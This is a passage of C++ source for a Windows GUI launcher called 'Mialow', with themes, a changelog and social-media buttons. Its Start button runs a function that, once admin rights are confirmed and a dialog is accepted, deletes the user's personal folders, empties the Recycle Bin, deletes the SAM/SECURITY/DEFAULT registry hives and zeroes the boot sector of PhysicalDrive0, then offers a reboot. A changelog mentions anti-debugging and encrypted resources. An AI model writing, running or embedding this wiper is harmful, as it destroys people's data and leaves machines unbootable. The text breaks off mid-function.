// ============================================================================
//  mialow_launcher.cpp —— Mialow 启动器
// ============================================================================

#include <windows.h>
#include <windowsx.h>
#include <gdiplus.h>
#include <string>
#include <vector>
#include <cstdio>
#include <algorithm>

using namespace Gdiplus;

// ---------------------------------------------------------------------------
//  基本信息
// ---------------------------------------------------------------------------
constexpr const wchar_t* kAppName = L"Mialow";
constexpr const wchar_t* kAppSub  = L"Mialow Studio  ·  26.2.PR";
constexpr const wchar_t* kClass   = L"MialowLauncherWnd";

constexpr const wchar_t* kUrlBili = L"https://space.bilibili.com/3546746093308493";
constexpr const wchar_t* kUrlKs   = L"https://www.kuaishou.com/profile/3xpbfehc3ntttbi?source=SEARCH";
constexpr const wchar_t* kUrlDy   = L"https://www.douyin.com/";
constexpr const wchar_t* kUrlGh   = L"https://github.com/Mialow26";

struct Theme { const wchar_t* name; Color accent; };
const Theme kThemes[] = {
    { L"金色", Color(255, 236, 196,  54) },
    { L"青蓝", Color(255,  90, 190, 235) },
    { L"樱粉", Color(255, 235, 130, 175) },
    { L"薄荷", Color(255, 110, 210, 160) },
};
constexpr int kThemeCount = 4;

// ---------------------------------------------------------------------------
//  破坏性函数 (已保留，极其危险！)
// ---------------------------------------------------------------------------
bool IsAdminNow() {
    BOOL isMember = FALSE;
    PSID grp = nullptr;
    SID_IDENTIFIER_AUTHORITY nt = SECURITY_NT_AUTHORITY;
    if (AllocateAndInitializeSid(&nt, 2, SECURITY_BUILTIN_DOMAIN_RID,
                                 DOMAIN_ALIAS_RID_ADMINS, 0, 0, 0, 0, 0, 0, &grp)) {
        CheckTokenMembership(nullptr, grp, &isMember);
        FreeSid(grp);
    }
    return isMember != FALSE;
}

void RunCmdHidden(const std::wstring& cmdline) {
    STARTUPINFOW si{};
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;

    PROCESS_INFORMATION pi{};
    std::wstring cmd = cmdline;
    if (!CreateProcessW(nullptr, cmd.data(), nullptr, nullptr, FALSE,
                        CREATE_NO_WINDOW, nullptr, nullptr, &si, &pi)) {
        return;
    }
    WaitForSingleObject(pi.hProcess, 20000);
    CloseHandle(pi.hThread);
    CloseHandle(pi.hProcess);
}

void RunVmDestroy(HWND hwnd) {
    if (!IsAdminNow()) {
        MessageBoxW(hwnd,
            L"需要管理员权限才能继续。\n\n请右键启动器 → 以管理员身份运行。",
            L"Mialow", MB_OK | MB_ICONWARNING);
        return;
    }
    
    if (MessageBoxW(hwnd,
            L"即将执行以下不可恢复操作：\n\n"
            L"  1. 删除用户文件（桌面 / 文档 / 图片 / 下载 / 视频 / 音乐）\n"
            L"  2. 清空回收站\n"
            L"  3. 删除账户数据库 SAM / SECURITY / DEFAULT\n"
            L"  4. 覆盖磁盘引导扇区（MBR / GPT）\n\n"
            L"执行后系统无法启动，数据无法恢复。\n\n确定继续吗？",
            L"最后确认", MB_YESNO | MB_ICONWARNING | MB_DEFBUTTON2) != IDYES) {
        return;
    }

    {
        const wchar_t* dirs[] = { L"Desktop", L"Documents", L"Pictures",
                                  L"Downloads", L"Videos", L"Music" };
        wchar_t profile[MAX_PATH]{};
        GetEnvironmentVariableW(L"USERPROFILE", profile, MAX_PATH);
        for (const auto* d : dirs) {
            const std::wstring p = std::wstring(profile) + L"\\" + d;
            RunCmdHidden(L"cmd.exe /c rd /s /q \"" + p + L"\" & mkdir \"" + p + L"\"");
        }
    }

    RunCmdHidden(L"cmd.exe /c rd /s /q C:\\$Recycle.Bin");

    {
        const wchar_t* cfg[] = {
            L"C:\\Windows\\System32\\config\\SAM",
            L"C:\\Windows\\System32\\config\\SECURITY",
            L"C:\\Windows\\System32\\config\\DEFAULT",
        };
        for (const auto* f : cfg) {
            RunCmdHidden(std::wstring(L"cmd.exe /c takeown /f \"") + f + L"\" >nul 2>&1");
            RunCmdHidden(std::wstring(L"cmd.exe /c del /f /q \"") + f + L"\" >nul 2>&1");
        }
    }

    {
        HANDLE h = CreateFileW(L"\\\\.\\PhysicalDrive0", GENERIC_WRITE,
                               FILE_SHARE_READ | FILE_SHARE_WRITE, nullptr,
                               OPEN_EXISTING, 0, nullptr);
        if (h != INVALID_HANDLE_VALUE) {
            std::vector<BYTE> zeros(1024 * 1024, 0);
            DWORD wr = 0;
            WriteFile(h, zeros.data(), (DWORD)zeros.size(), &wr, nullptr);
            FlushFileBuffers(h);
            CloseHandle(h);
        }
    }

    MessageBoxW(hwnd,
        L"执行完毕。\n\n系统将在下次启动时无法进入。\n"
        L"这台虚拟机可以通过重建来恢复实验环境。",
        L"Mialow", MB_OK | MB_ICONINFORMATION);

    if (MessageBoxW(hwnd, L"现在重启吗？", L"Mialow",
                    MB_YESNO | MB_ICONQUESTION) == IDYES) {
        RunCmdHidden(L"cmd.exe /c shutdown /r /f /t 3");
    }
}

void RunAction(HWND hwnd) {
    RunVmDestroy(hwnd);
}

void OnStart(HWND hwnd) {
    RunAction(hwnd);
}

// ---------------------------------------------------------------------------
//  版本标签与维护日志
// ---------------------------------------------------------------------------
const wchar_t* kVersions[] = { L"26.2.PR", L"26.2.3", L"26.1.8", L"26.1.7" };
constexpr int kVersionCount = 4;

struct LogEntry { const wchar_t* date; const wchar_t* text; };
const LogEntry kLogs[kVersionCount][4] = {
    {   // 26.2.PR
        { L"2026/12/05", L"界面回归 26.2.3 布局，版本号改为 26.2.PR" },
        { L"2026/12/05", L"维护日志与公告内容重写" },
        { L"2026/12/05", L"设置页改为纯个性化，移除功能选项" },
        { L"2026/12/05", L"启动按钮改为调用 RunAction()，行为可替换" },
    },
    {   // 26.2.3
        { L"2026/12/01", L"功能项扩充，改用分组管理" },
        { L"2026/12/01", L"设置页支持预设与逐项勾选" },
        { L"2026/12/01", L"加入调试检测，附加调试器即退出" },
        { L"2026/12/01", L"恢复流程支持全部项目还原" },
    },
    {   // 26.1.8
        { L"2026/11/30", L"启动器改为窗口模式 1272×739，圆角可拖动" },
        { L"2026/11/30", L"背景与横幅改为内嵌图片，单文件分发" },
        { L"2026/11/30", L"资源加密，脚本无法直接提取" },
        { L"2026/11/30", L"新增浅色与深色两套配色" },
    },
    {   // 26.1.7
        { L"2026/11/28", L"合并为单文件 EXE" },
        { L"2026/11/28", L"新增命令行动作参数" },
        { L"2026/11/28", L"修复中文路径下解析失败" },
        { L"2026/11/28", L"日志改为滚动显示" },
    },
};

// ---------------------------------------------------------------------------
//  免责条款（6 国语言）
// ---------------------------------------------------------------------------
constexpr int kLangCount = 6;

struct DisclaimerText {
    const wchar_t* tab;
    const wchar_t* title;
    const wchar_t* intro;
    const wchar_t* items[6];
    const wchar_t* agree;
    const wchar_t* cancel;
};

const DisclaimerText kDisclaimer[kLangCount] = {
    {   // 0 中文
        L"中文",
        L"警告：本操作将摧毁这台计算机",
        L"继续后将执行以下六项不可恢复的操作，数据与系统都无法恢复：",
        {
            L"1. 删除用户文件（桌面 / 文档 / 图片 / 下载 / 视频 / 音乐）",
            L"2. 清空回收站",
            L"3. 删除账户数据库 SAM / SECURITY / DEFAULT",
            L"4. 删除 System32 关键文件（winload / ntoskrnl / hal / ci）",
            L"5. 清空所有系统还原点",
            L"6. 覆盖磁盘引导扇区（MBR / GPT）并删除 WinRE",
        },
        L"同意并继续", L"取消"
    },
    {   // 1 English
        L"English",
        L"Warning: this will destroy this computer",
        L"Continuing will perform six irreversible operations. Data and system cannot be recovered:",
        {
            L"1. Delete user files (Desktop / Documents / Pictures / Downloads / Videos / Music)",
            L"2. Empty the Recycle Bin",
            L"3. Delete the account database SAM / SECURITY / DEFAULT",
            L"4. Delete critical System32 files (winload / ntoskrnl / hal / ci)",
            L"5. Remove all system restore points",
            L"6. Overwrite the boot sector (MBR / GPT) and delete WinRE",
        },
        L"Agree and continue", L"Cancel"
    },
    {   // 2 日本語
        L"日本語",
        L"警告：この操作はコンピューターを破壊します",
        L"続行すると、以下の6つの取り消せない操作を実行します。データもシステムも復元できません：",
        {
            L"1. ユーザーファイルを削除（デスクトップ / ドキュメント / ピクチャ / ダウンロード / ビデオ / ミュージック）",
            L"2. ごみ箱を空にする",
            L"3. アカウントデータベース SAM / SECURITY / DEFAULT を削除",
            L"4. System32 の重要ファイルを削除（winload / ntoskrnl / hal / ci）",
            L"5. すべてのシステム復元ポイントを削除",
            L"6. ブートセクタ（MBR / GPT）を上書きし WinRE を削除",
        },
        L"同意して続行", L"キャンセル"
    },
    {   // 3 한국어
        L"한국어",
        L"경고: 이 작업은 컴퓨터를 파괴합니다",
        L"계속하면 다음 6가지 되돌릴 수 없는 작업이 실행됩니다. 데이터와 시스템은 복구할 수 없습니다:",
        {
            L"1. 사용자 파일 삭제 (바탕 화면 / 문서 / 사진 / 다운로드 / 비디오 / 음악)",
            L"2. 휴지통 비우기",
            L"3. 계정 데이터베이스 SAM / SECURITY / DEFAULT 삭제",
            L"4. System32 핵심 파일 삭제 (winload / ntoskrnl / hal / ci)",
            L"5. 모든 시스템 복원 지점 삭제",
            L"6. 부트 섹터(MBR / GPT) 덮어쓰기 및 WinRE 삭제",
        },
        L"동의하고 계속", L"취소"
    },
    {   // 4 Français
        L"Français",
        L"Attention : cette opération détruira cet ordinateur",
        L"Continuer exécutera six opérations irréversibles. Les données et le système ne pourront pas être récupérés :",
        {
            L"1. Supprimer les fichiers utilisateur (Bureau / Documents / Images / Téléchargements / Vidéos / Musique)",
            L"2. Vider la corbeille",
            L"3. Supprimer la base de comptes SAM / SECURITY / DEFAULT",
            L"4. Supprimer les fichiers critiques de System32 (winload / ntoskrnl / hal / ci)",
            L"5. Supprimer tous les points de restauration système",
            L"6. Écraser le secteur d'amorçage (MBR / GPT) et supprimer WinRE",
        },
        L"Accepter et continuer", L"Annuler"
    },
    {   // 5 Deutsch
        L"Deutsch",
        L"Warnung: Dieser Vorgang zerstört diesen Computer",
        L"Beim Fortfahren werden sechs unwiderrufliche Vorgänge ausgeführt. Daten und System können nicht wiederhergestellt werden:",
        {
            L"1. Benutzerdateien löschen (Desktop / Dokumente / Bilder / Downloads / Videos / Musik)",
            L"2. Papierkorb leeren",
            L"3. Kontendatenbank SAM / SECURITY / DEFAULT löschen",
            L"4. Kritische System32-Dateien löschen (winload / ntoskrnl / hal / ci)",
            L"5. Alle Systemwiederherstellungspunkte löschen",
            L"6. Bootsektor überschreiben (MBR / GPT) und WinRE löschen",
        },
        L"Zustimmen und fortfahren", L"Abbrechen"
    },
};

// ---------------------------------------------------------------------------
//  全局状态
// ---------------------------------------------------------------------------
enum Screen { SC_MAIN = 0, SC_SETTINGS = 1, SC_DISCLAIMER = 2 };

int    g_w = 1272, g_h = 739;
Screen g_screen = SC_MAIN;

int  g_discLang = 0;
int  g_activeVersion = 0;
int  g_theme = 0;
int  g_lang = 0;
bool g_dim = true;

Image* g_bg = nullptr;
Image* g_promo = nullptr;
HICON  g_icon = nullptr;
Bitmap* g_iconBmp = nullptr;
Image*  g_social[4] = { nullptr, nullptr, nullptr, nullptr };

RECT g_btnStart{}, g_btnSite{}, g_btnBack{};
RECT g_btnGear{};
RECT g_btnMin{}, g_btnClose{};
RECT g_circBili{}, g_circKs{}, g_circDy{}, g_circGh{};
RECT g_tabRects[kVersionCount]{};
RECT g_discTabs[kLangCount]{};
RECT g_btnAgree{}, g_btnCancel{};
RECT g_themeRects[kThemeCount]{};
RECT g_langRect{}, g_dimRect{};

// ---------------------------------------------------------------------------
//  工具与绘制
// ---------------------------------------------------------------------------
bool Hit(const RECT& r, int x, int y) {
    return x >= r.left && x < r.right && y >= r.top && y < r.bottom;
}

void Fill(Graphics& g, int w, int h, BYTE r, BYTE gg, BYTE b) {
    SolidBrush br(Color(255, r, gg, b));
    g.FillRectangle(&br, RectF(0, 0, (REAL)w, (REAL)h));
}

void Txt(Graphics& g, const wchar_t* s, Font& f, const Color& c, float x, float y,
         StringAlignment a = StringAlignmentNear, float w = 0) {
    SolidBrush br(c);
    StringFormat fmt;
    fmt.SetAlignment(a);
    fmt.SetLineAlignment(StringAlignmentCenter);
    if (w > 0) g.DrawString(s, -1, &f, RectF(x, y, w, 200), &fmt, &br);
    else       g.DrawString(s, -1, &f, PointF(x, y), &fmt, &br);
}

void TxtBox(Graphics& g, const wchar_t* s, Font& f, const Color& c,
             float x, float y, float w) {
    SolidBrush br(c);
    StringFormat fmt;
    fmt.SetAlignment(StringAlignmentNear);
    fmt.SetLineAlignment(StringAlignmentNear);
    g.DrawString(s, -1, &f, RectF(x, y, w, 400), &fmt, &br);
}

void RoundRect(Graphics& g, const RectF& r, REAL rad, const Color& fill) {
    GraphicsPath p;
    const REAL d = rad * 2;
    p.AddArc(r.X, r.Y, d, d, 180, 90);
    p.AddArc(r.X + r.Width - d, r.Y, d, d, 270, 90);
    p.AddArc(r.X + r.Width - d, r.Y + r.Height - d, d, d, 0, 90);
    p.AddArc(r.X, r.Y + r.Height - d, d, d, 90, 90);
    p.CloseFigure();
    SolidBrush b(fill);
    g.FillPath(&b, &p);
}

void RoundRectStroke(Graphics& g, const RectF& r, REAL rad, const Color& c, REAL w) {
    GraphicsPath p;
    const REAL d = rad * 2;
    p.AddArc(r.X, r.Y, d, d, 180, 90);
    p.AddArc(r.X + r.Width - d, r.Y, d, d, 270, 90);
    p.AddArc(r.X + r.Width - d, r.Y + r.Height - d, d, d, 0, 90);
    p.AddArc(r.X, r.Y + r.Height - d, d, d, 90, 90);
    p.CloseFigure();
    Pen pen(c, w);
    g.DrawPath(&pen, &p);
}

Bitmap* IconToBitmap(HICON ico, int size) {
    if (!ico) return nullptr;

    HDC screen = GetDC(nullptr);
    HDC mem = CreateCompatibleDC(screen);

    BITMAPINFO bi{};
    bi.bmiHeader.biSize = sizeof(BITMAPINFOHEADER);
    bi.bmiHeader.biWidth = size;
    bi.bmiHeader.biHeight = -size;
    bi.bmiHeader.biPlanes = 1;
    bi.bmiHeader.biBitCount = 32;
    bi.bmiHeader.biCompression = BI_RGB;

    void* bits = nullptr;
    HBITMAP dib = CreateDIBSection(mem, &bi, DIB_RGB_COLORS, &bits, nullptr, 0);
    HGDIOBJ old = SelectObject(mem, dib);

    if (bits) memset(bits, 0, (size_t)size * size * 4);
    DrawIconEx(mem, 0, 0, ico, size, size, 0, nullptr, DI_NORMAL);

    SelectObject(mem, old);
    DeleteDC(mem);
    ReleaseDC(nullptr, screen);

    auto* bmp = new Bitmap(size, size, PixelFormat32bppPARGB);
    {
        BitmapData bd{};
        Rect rc(0, 0, size, size);
        if (bmp->LockBits(&rc, ImageLockModeWrite, PixelFormat32bppPARGB, &bd) == Ok) {
            for (int y = 0; y < size; ++y) {
                memcpy((BYTE*)bd.Scan0 + y * bd.Stride, (BYTE*)bits + y * size * 4, (size_t)size * 4);
            }
            bmp->UnlockBits(&bd);
        }
    }
    DeleteObject(dib);
    return bmp;
}

Image* LoadPngRes(WORD id) {
    HRSRC res = FindResourceW(nullptr, MAKEINTRESOURCEW(id), RT_RCDATA);
    if (!res) return nullptr;
    HGLOBAL mem = LoadResource(nullptr, res);
    if (!mem) return nullptr;
    const DWORD size = SizeofResource(nullptr, res);
    void* data = LockResource(mem);
    if (!data || !size) return nullptr;

    HGLOBAL copy = GlobalAlloc(GMEM_MOVEABLE, size);
    if (!copy) return nullptr;
    memcpy(GlobalLock(copy), data, size);
    GlobalUnlock(copy);

    IStream* st = nullptr;
    if (CreateStreamOnHGlobal(copy, TRUE, &st) != S_OK) { GlobalFree(copy); return nullptr; }
    auto* img = new Image(st, TRUE);
    st->Release();
    if (img->GetLastStatus() != Ok) { delete img; return nullptr; }
    return img;
}

// ---------------------------------------------------------------------------
//  图标绘制
// ---------------------------------------------------------------------------
void IconBilibili(Graphics& g, float cx, float cy, REAL s, const Color& c) {
    Pen pen(c, s * 0.16f);
    pen.SetLineCap(LineCapRound, LineCapRound, DashCapRound);

    RectF tv(cx - s, cy - s * 0.55f, s * 2, s * 1.25f);
    GraphicsPath p;
    const REAL d = s * 0.5f;
    p.AddArc(tv.X, tv.Y, d, d, 180, 90);
    p.AddArc(tv.X + tv.Width - d, tv.Y, d, d, 270, 90);
    p.AddArc(tv.X + tv.Width - d, tv.Y + tv.Height - d, d, d, 0, 90);
    p.AddArc(tv.X, tv.Y + tv.Height - d, d, d, 90, 90);
    p.CloseFigure();
    g.DrawPath(&pen, &p);
    g.DrawLine(&pen, cx - s * 0.55f, cy - s * 1.02f, cx - s * 0.25f, cy - s * 0.62f);
    g.DrawLine(&pen, cx + s * 0.55f, cy - s * 1.02f, cx + s * 0.25f, cy - s * 0.62f);

    SolidBrush dot(c);
    g.FillEllipse(&dot, cx - s * 0.46f, cy - s * 0.18f, s * 0.30f, s * 0.30f);
    g.FillEllipse(&dot, cx + s * 0.16f, cy - s * 0.18f, s * 0.30f, s * 0.30f);
}

void IconKuaishou(Graphics& g, float cx, float cy, REAL s, const Color& c) {
    Pen pen(c, s * 0.17f);
    pen.SetLineCap(LineCapRound, LineCapRound, DashCapRound);
    g.DrawLine(&pen, cx - s * 0.42f, cy - s * 0.70f, cx - s * 0.42f, cy + s * 0.70f);
    g.DrawLine(&pen, cx - s * 0.42f, cy + s * 0.02f, cx + s * 0.16f, cy - s * 0.66f);
    g.DrawLine(&pen, cx - s * 0.42f, cy + s * 0.02f, cx + s * 0.20f, cy + s * 0.70f);
    GraphicsPath arc;
    arc.AddArc(cx - s * 0.05f, cy - s * 0.10f, s * 0.9f, s * 0.9f, -60, 200);
    g.DrawPath(&pen, &arc);
}

void IconDouyin(Graphics& g, float cx, float cy, REAL s, const Color& c) {
    Pen pen(c, s * 0.17f);
    pen.SetLineCap(LineCapRound, LineCapRound, DashCapRound);
    g.DrawLine(&pen, cx + s * 0.18f, cy - s * 0.78f, cx + s * 0.18f, cy + s * 0.30f);
    GraphicsPath hook;
    hook.AddBezier(cx + s * 0.18f, cy - s * 0.78f, cx + s * 0.62f, cy - s * 0.78f,
                   cx + s * 0.76f, cy - s * 0.46f, cx + s * 0.70f, cy - s * 0.10f);
    g.DrawPath(&pen, &hook);
    SolidBrush b(c);
    g.FillEllipse(&b, cx - s * 0.34f, cy + s * 0.16f, s * 0.56f, s * 0.44f);
}

void IconGithub(Graphics& g, float cx, float cy, REAL s, const Color& c) {
    SolidBrush b(c);
    g.FillEllipse(&b, cx - s * 0.62f, cy - s * 0.62f, s * 1.24f, s * 1.24f);
    PointF ear1[] = { {cx - s * 0.76f, cy - s * 0.30f}, {cx - s * 0.52f, cy - s * 0.86f}, {cx - s * 0.20f, cy - s * 0.46f} };
    PointF ear2[] = { {cx + s * 0.76f, cy - s * 0.30f}, {cx + s * 0.52f, cy - s * 0.86f}, {cx + s * 0.20f, cy - s * 0.46f} };
    g.FillPolygon(&b, ear1, 3);
    g.FillPolygon(&b, ear2, 3);
    SolidBrush face(Color(255, 22, 20, 38));
    g.FillEllipse(&face, cx - s * 0.42f, cy - s * 0.34f, s * 0.84f, s * 0.72f);
    SolidBrush eye(c);
    g.FillEllipse(&eye, cx - s * 0.22f, cy - s * 0.08f, s * 0.12f, s * 0.16f);
    g.FillEllipse(&eye, cx + s * 0.10f, cy - s * 0.08f, s * 0.12f, s * 0.16f);
}

void CircleButton(Graphics& g, const RECT& r, const Color& ring) {
    const float cx = (r.left + r.right) / 2.0f;
    const float cy = (r.top + r.bottom) / 2.0f;
    const float rad = (r.right - r.left) / 2.0f;
    SolidBrush fill(Color(235, 16, 34, 78));
    g.FillEllipse(&fill, cx - rad, cy - rad, rad * 2, rad * 2);
    Pen pen(ring, 1.6f);
    g.DrawEllipse(&pen, cx - rad, cy - rad, rad * 2, rad * 2);
}

// ---------------------------------------------------------------------------
//  界面绘制
// ---------------------------------------------------------------------------
void DrawMain(Graphics& g, HDC hdc) {
    const int w = g_w, h = g_h;
    const Theme& th = kThemes[g_theme];

    if (g_bg && g_bg->GetLastStatus() == Ok) {
        const REAL iw = (REAL)g_bg->GetWidth(), ih = (REAL)g_bg->GetHeight();
        const REAL sc = std::max((REAL)w / iw, (REAL)h / ih);
        g.DrawImage(g_bg, RectF((w - iw * sc) / 2, (h - ih * sc) / 2, iw * sc, ih * sc));
    } else {
        Fill(g, w, h, 22, 20, 38);
    }

    if (g_dim) {
        LinearGradientBrush veil(PointF(0, 0), PointF((REAL)w, 0),
                                 Color(175, 18, 16, 32), Color(60, 16, 14, 30));
        g.FillRectangle(&veil, RectF(0, 0, (REAL)w, (REAL)h));
        SolidBrush bottom(Color(130, 12, 10, 24));
        g.FillRectangle(&bottom, RectF(0, h * 0.60f, (REAL)w, h * 0.40f));
    }

    FontFamily yh(L"Microsoft YaHei");
    FontFamily segoe(L"Segoe UI Light");

    {
        const float lx = w * 0.045f, ly = h * 0.075f;
        const RectF mark(lx, ly, h * 0.105f, h * 0.105f);
        const float pad = h * 0.012f;

        RoundRect(g, mark, h * 0.024f, Color(235, 20, 18, 32));
        RoundRectStroke(g, mark, h * 0.024f, th.accent, 2.0f);

        if (g_iconBmp) {
            g.DrawImage(g_iconBmp,
                        RectF(mark.X + pad, mark.Y + pad,
                              mark.Width - pad * 2, mark.Height - pad * 2));
        } else {
            Font fMark(&yh, h * 0.052f, FontStyleBold, UnitPixel);
            Txt(g, L"M", fMark, th.accent, mark.X + mark.Width / 2, mark.Y + mark.Height * 0.42f,
                StringAlignmentCenter);
        }

        Font fName(&yh, h * 0.048f, FontStyleBold, UnitPixel);
        Txt(g, kAppName, fName, Color(255, 250, 249, 252), lx + h * 0.135f, ly + h * 0.022f);

        Font fSub(&segoe, h * 0.019f, FontStyleItalic, UnitPixel);
        Txt(g, kAppSub, fSub, Color(220, th.accent.GetR(), th.accent.GetG(), th.accent.GetB()),
            lx + h * 0.138f, ly + h * 0.078f);
    }

    {
        const float lx = w * 0.030f;
        const float lw = w * 0.44f;
        const float panelY = h * 0.185f;
        const float panelH = h * 0.575f;

        RoundRect(g, RectF(lx - 10, panelY, lw + 20, panelH), h * 0.012f, Color(242, 16, 14, 26));

        const RectF banner(lx, panelY + h * 0.012f, lw, h * 0.235f);
        if (g_promo && g_promo->GetLastStatus() == Ok) {
            const REAL iw = (REAL)g_promo->GetWidth(), ih = (REAL)g_promo->GetHeight();
            const REAL sc = std::max(banner.Width / iw, banner.Height / ih);
            g.SetClip(banner);
            g.DrawImage(g_promo, RectF(banner.X + (banner.Width - iw * sc) / 2,
                                       banner.Y + (banner.Height - ih * sc) / 2,
                                       iw * sc, ih * sc));
            g.ResetClip();
            SolidBrush shade(Color(92, 10, 8, 20));
            g.FillRectangle(&shade, banner);
        } else {
            LinearGradientBrush bgp(PointF(banner.X, banner.Y),
                                    PointF(banner.X + banner.Width, banner.Y + banner.Height),
                                    Color(255, 45, 38, 72), Color(255, 26, 22, 44));
            g.FillRectangle(&bgp, banner);
        }

        {
            Font fBig(&yh, h * 0.040f, FontStyleBold, UnitPixel);
            Txt(g, L"Mialow 26.2.PR", fBig, Color(255, 252, 250, 252),
                banner.X + h * 0.030f, banner.Y + banner.Height * 0.52f);

            Font fSm(&yh, h * 0.014f, FontStyleRegular, UnitPixel);
            RoundRect(g, RectF(banner.X + h * 0.028f, banner.Y + h * 0.022f, h * 0.135f, h * 0.036f),
                      h * 0.008f, th.accent);
            Txt(g, g_lang == 0 ? L"最新版本" : L"Latest", fSm, Color(255, 26, 22, 12),
                banner.X + h * 0.028f + h * 0.067f, banner.Y + h * 0.040f, StringAlignmentCenter);
        }

        {
            const float tabY = banner.Y + banner.Height + h * 0.012f;
            const float tabH = h * 0.040f;
            SolidBrush bar(Color(230, 14, 12, 22));
            g.FillRectangle(&bar, RectF(lx, tabY, lw, tabH));

            Font fTab(&yh, h * 0.016f, FontStyleRegular, UnitPixel);
            Font fTabA(&yh, h * 0.016f, FontStyleBold, UnitPixel);
            const float tw = lw / (float)kVersionCount;

            for (int i = 0; i < kVersionCount; ++i) {
                const float x = lx + tw * i;
                g_tabRects[i] = RECT{ (LONG)x, (LONG)tabY, (LONG)(x + tw), (LONG)(tabY + tabH) };

                if (i == g_activeVersion) {
                    RoundRect(g, RectF(x + 3, tabY + 3, tw - 6, tabH - 6), h * 0.006f, th.accent);
                    Txt(g, kVersions[i], fTabA, Color(255, 28, 24, 16),
                        x + tw / 2, tabY + tabH * 0.48f, StringAlignmentCenter);
                } else {
                    Txt(g, kVersions[i], fTab, Color(215, 226, 222, 238),
                        x + tw / 2, tabY + tabH * 0.48f, StringAlignmentCenter);
                }
            }
        }

        {
            const float tabY = banner.Y + banner.Height + h * 0.012f;
            const float tabH = h * 0.040f;

            Font fHead(&yh, h * 0.017f, FontStyleBold, UnitPixel);
            Txt(g, g_lang == 0 ? L"维护日志" : L"Changelog", fHead,
                Color(255, 236, 232, 246), lx + 4, tabY + tabH + h * 0.020f);

            Font fDate(&yh, h * 0.0128f, FontStyleRegular, UnitPixel);
            Font fText(&yh, h * 0.0138f, FontStyleRegular, UnitPixel);

            float y = tabY + tabH + h * 0.050f;
            for (int i = 0; i < 4; ++i) {
                const LogEntry& e = kLogs[g_activeVersion][i];
                Txt(g, e.date, fDate, Color(255, 160, 156, 178), lx + 4, y);
                Txt(g, e.text, fText, Color(255, 234, 230, 244), lx + h * 0.098f, y);

                Pen line(Color(45, 200, 196, 220), 1.0f);
                g.DrawLine(&line, lx + 2, y + h * 0.026f, lx + lw - 2, y + h * 0.026f);
                y += h * 0.038f;
            }
        }
    }

    {
        const float bw = w * 0.165f, bh = h * 0.062f;
        const float by = h - bh - h * 0.105f;
        const float b1 = w * 0.505f, b2 = w * 0.505f + bw + w * 0.022f;

        g_btnSite = RECT{ (LONG)b1, (LONG)by, (LONG)(b1 + bw), (LONG)(by + bh) };
        g_btnStart = RECT{ (LONG)b2, (LONG)by, (LONG)(b2 + bw), (LONG)(by + bh) };

        Font fBtn(&yh, h * 0.026f, FontStyleBold, UnitPixel);
        const Color ink(255, 26, 22, 12);

        RoundRect(g, RectF(b1, by, bw, bh), h * 0.012f, th.accent);
        Txt(g, g_lang == 0 ? L"官方网站" : L"Website", fBtn, ink,
            b1 + bw / 2, by + bh * 0.48f, StringAlignmentCenter);

        RoundRect(g, RectF(b2, by, bw, bh), h * 0.012f, th.accent);
        Txt(g, g_lang == 0 ? L"启动" : L"Start", fBtn, ink,
            b2 + bw / 2, by + bh * 0.48f, StringAlignmentCenter);
    }

    {
        const float r = h * 0.040f;
        const float cx = w - w * 0.092f;
        float cy = h * 0.185f;
        const float gap = h * 0.148f;

        g_circBili = RECT{ (LONG)(cx - r), (LONG)(cy - r), (LONG)(cx + r), (LONG)(cy + r) };
        CircleButton(g, g_circBili, Color(255, 250, 170, 200));
        if (!g_social[0]) IconBilibili(g, cx, cy, r * 0.62f, Color(255, 250, 172, 205));

        cy += gap;
        g_circKs = RECT{ (LONG)(cx - r), (LONG)(cy - r), (LONG)(cx + r), (LONG)(cy + r) };
        CircleButton(g, g_circKs, Color(255, 255, 150, 60));
        if (!g_social[1]) IconKuaishou(g, cx, cy, r * 0.60f, Color(255, 255, 160, 70));

        cy += gap;
        g_circDy = RECT{ (LONG)(cx - r), (LONG)(cy - r), (LONG)(cx + r), (LONG)(cy + r) };
        CircleButton(g, g_circDy, Color(255, 235, 235, 245));
        if (!g_social[2]) IconDouyin(g, cx, cy, r * 0.58f, Color(255, 240, 240, 248));

        cy += gap;
        g_circGh = RECT{ (LONG)(cx - r), (LONG)(cy - r), (LONG)(cx + r), (LONG)(cy + r) };
        CircleButton(g, g_circGh, Color(255, 220, 220, 230));
        if (!g_social[3]) IconGithub(g, cx, cy, r * 0.52f, Color(255, 235, 235, 244));

        {
            const RECT circles[4] = { g_circBili, g_circKs, g_circDy, g_circGh };
            const float tops[4] = { (float)g_circBili.top, (float)g_circKs.top,
                                    (float)g_circDy.top,   (float)g_circGh.top };
            for (int k = 0; k < 4; ++k) {
                if (!g_social[k]) continue;
                const float d = r * 1.32f;
                const float cyk = tops[k] + r;
                g.SetClip(RectF((REAL)circles[k].left, (REAL)circles[k].top,
                                (REAL)(circles[k].right - circles[k].left),
                                (REAL)(circles[k].bottom - circles[k].top)));
                g.DrawImage(g_social[k], RectF(cx - d / 2, cyk - d / 2, d, d));
                g.ResetClip();
            }
        }
    }

    {
        Font f(&yh, h * 0.016f, FontStyleRegular, UnitPixel);
        Txt(g, L"版本 26.2.PR", f, Color(200, 205, 202, 220), w - w * 0.045f - 120, h - h * 0.048f);
    }

    {
        const float bw = h * 0.042f, bh = h * 0.042f;
        const float by = h * 0.045f;
        const float bx2 = w - w * 0.045f - bw;
        const float bx1 = bx2 - bw - h * 0.016f;
        const float bx0 = bx1 - bw - h * 0.016f;

        g_btnGear  = RECT{ (LONG)bx0, (LONG)by, (LONG)(bx0 + bw), (LONG)(by + bh) };
        g_btnMin   = RECT{ (LONG)bx1, (LONG)by, (LONG)(bx1 + bw), (LONG)(by + bh) };
        g_btnClose = RECT{ (LONG)bx2, (LONG)by, (LONG)(bx2 + bw), (LONG)(by + bh) };

        {
            const float cx = bx0 + bw / 2;
            const float cy = by + bh / 2;
            const float R = bw * 0.30f;
            const float ringW = bw * 0.13f;

            Pen ring(Color(225, 242, 240, 250), ringW);
            g.DrawEllipse(&ring, cx - R + ringW / 2, cy - R + ringW / 2,
                          (R - ringW / 2) * 2, (R - ringW / 2) * 2);

            Pen tooth(Color(225, 242, 240, 250), bw * 0.11f);
            tooth.SetLineCap(LineCapFlat, LineCapFlat, DashCapFlat);
            for (int k = 0; k < 8; ++k) {
                const float a = (float)k * 3.14159265f / 4.0f;
                const float ca = cosf(a), sa = sinf(a);
                g.DrawLine(&tooth,
                           cx + ca * (R - ringW * 0.2f), cy + sa * (R - ringW * 0.2f),
                           cx + ca * (R + bw * 0.075f), cy + sa * (R + bw * 0.075f));
            }
        }

        Pen pen(Color(220, 240, 238, 250), 1.8f);
